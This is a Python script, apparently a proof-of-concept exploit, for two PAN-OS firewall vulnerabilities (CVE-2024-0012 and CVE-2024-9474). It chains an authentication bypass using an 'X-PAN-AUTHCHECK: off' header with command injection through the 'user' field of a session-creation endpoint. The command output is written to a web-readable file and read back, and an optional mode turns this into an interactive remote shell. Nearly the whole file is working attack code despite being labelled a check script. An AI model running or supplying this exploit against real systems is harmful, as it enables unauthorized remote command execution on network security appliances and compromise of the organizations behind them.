'''
(*) CVE-2024-0012 PAN-OS: Authentication Bypass in the Management Web Interface (PAN-SA-2024-0015)
(*) CVE-2024-9474 PAN-OS: Privilege Escalation (PE) Vulnerability in the Web Management Interface
'''
import requests
import argparse
import sys
from urllib.parse import urljoin
import logging
import urllib3
from requests.packages.urllib3.exceptions import InsecureRequestWarning

def setup_logging():
    logging.basicConfig(
        level=logging.INFO,
        format='%(asctime)s - %(levelname)s - %(message)s'
    )


class Vuln:
    def __init__(self, base_url, verify_ssl=False, command=None, timeout=30):
        self.base_url = base_url
        self.verify_ssl = verify_ssl
        self.command = command
        self.timeout = timeout
        self.session = requests.Session()
        
        if not verify_ssl:
            urllib3.disable_warnings(InsecureRequestWarning)
            self.session.verify = False
    
    def make_request(self, method, endpoint, **kwargs):
        try:
            url = urljoin(self.base_url, endpoint)
            kwargs['timeout'] = self.timeout
            kwargs['verify'] = self.verify_ssl
            kwargs['allow_redirects'] = False
            #kwargs['proxies'] = { "http": "http://127.0.0.1:8888","https": "http://127.0.0.1:8888"}
            
            response = self.session.request(method, url, **kwargs)
            response.raise_for_status()
            return response
            
        except requests.exceptions.SSLError as e:
            logging.error(f"SSL Error: {str(e)}")
            logging.info("Try using --no-verify if the target uses self-signed certificates")
            return None
        except requests.exceptions.RequestException as e:
            logging.error(f"Request failed: {str(e)}")
            return None

    def create_initial_session(self):
        """Create initial session with command injection payload"""
        headers = {
            'X-PAN-AUTHCHECK': 'off',
            'Content-Type': 'application/x-www-form-urlencoded'
        }
        
        payload = f'`echo $({self.command})>/var/appweb/htdocs/w`'
        
        # The length of the executed command cannot exceed 63 characters.
        if len(payload) > 63:
            print("[Warning] The command length exceeds 63 characters!!!")
        
        # Command injection payload to write system info to file
        data = {
            'user': f'{payload}',
            'userRole': 'superuser',
            'remoteHost': '',
            'vsys': 'vsys1'
        }
        
        response = self.make_request('POST', '/php/utils/createRemoteAppwebSession.php/helloworld.js.map', headers=headers, data=data)
        
        if response and 'PHPSESSID' in response.cookies:
            phpsessid = response.cookies['PHPSESSID']
            return phpsessid
        return None

    def trigger_execution(self, phpsessid):
        """Trigger command execution via index page"""
        headers = {
            'Cookie': f'PHPSESSID={phpsessid}',
        }
        
        response = self.make_request('GET', '/index.php/.js.map', headers=headers)
        return response

    def verify_execution(self):
        """Verify command execution by checking created file"""
        response = self.make_request('GET', '/w')
        return response

def main():
    parser = argparse.ArgumentParser(description='Vulnerability Check Script')
    parser.add_argument('--url', required=True, help='Target base URL (http:// or https://)')
    parser.add_argument('--no-verify', action='store_true', help='Disable SSL verification')
    parser.add_argument('--timeout', type=int, default=30, help='Request timeout in seconds')
    parser.add_argument('--shell', action='store_true', help='Open the command execution terminal')
    args = parser.parse_args()
    
    setup_logging()
    logging.info(f"Starting vulnerability check against {args.url}")
    try:
        checker = Vuln(
            args.url,
            verify_ssl=not args.no_verify,
            command='uname -a',
            timeout=args.timeout
        )
        
        # Step 1: Create session with command injection payload
        phpsessid = checker.create_initial_session()
        if phpsessid:
            logging.info(f"Initial session created: {phpsessid}")
        else:
            logging.error("Session creation failed")
            return

        # Step 2: Trigger command execution
        trigger_execution_response = checker.trigger_execution(phpsessid)
        if trigger_execution_response and trigger_execution_response.status_code == 200:
            logging.info("Command execution triggered successfully")
            logging.info(f"Trigger response status: {trigger_execution_response.status_code}")
            if trigger_execution_response.text:
                logging.info(f"Response content length: {len(trigger_execution_response.text)}")
            
            # Step 3: Verify the result
            logging.info("Command execution verified")
            verify_execution_response = checker.verify_execution()
            if verify_execution_response and verify_execution_response.status_code == 200:
                if verify_execution_response.text:
                    logging.info(f"System info: {verify_execution_response.text.strip()}")
                    logging.info("Verification completed successfully")
            else:
                logging.error("Verification failed - file not created or accessible")
                return
        else:
            logging.error("Command execution trigger failed")
            return

        # Open the command execution terminal
        if args.shell:
            logging.info("###########################################")
            logging.info("### Open the command execution terminal ###")
            logging.info("###########################################")

            while True:
                command = input("#: ")
                if command == "exit":
                    return
                
                shell = Vuln(
                    args.url,
                    verify_ssl=not args.no_verify,
                    command=command,
                    timeout=args.timeout
                )
                
                phpsessid = shell.create_initial_session()
                if not phpsessid:
                    logging.error("Session creation failed")
                    continue
                trigger_execution_response = checker.trigger_execution(phpsessid)
                if trigger_execution_response and trigger_execution_response.status_code == 200:         
                    verify_execution_response = checker.verify_execution()
                    if verify_execution_response and verify_execution_response.status_code == 200:
                        if verify_execution_response.text:
                            print(verify_execution_response.text.strip())
                    else:
                        logging.error("Verification failed - file not created or accessible")
                        continue
                else:
                    logging.error("Command execution trigger failed")
                    continue
    except KeyboardInterrupt:
        sys.exit(0)
    

if __name__ == "__main__":
    main()
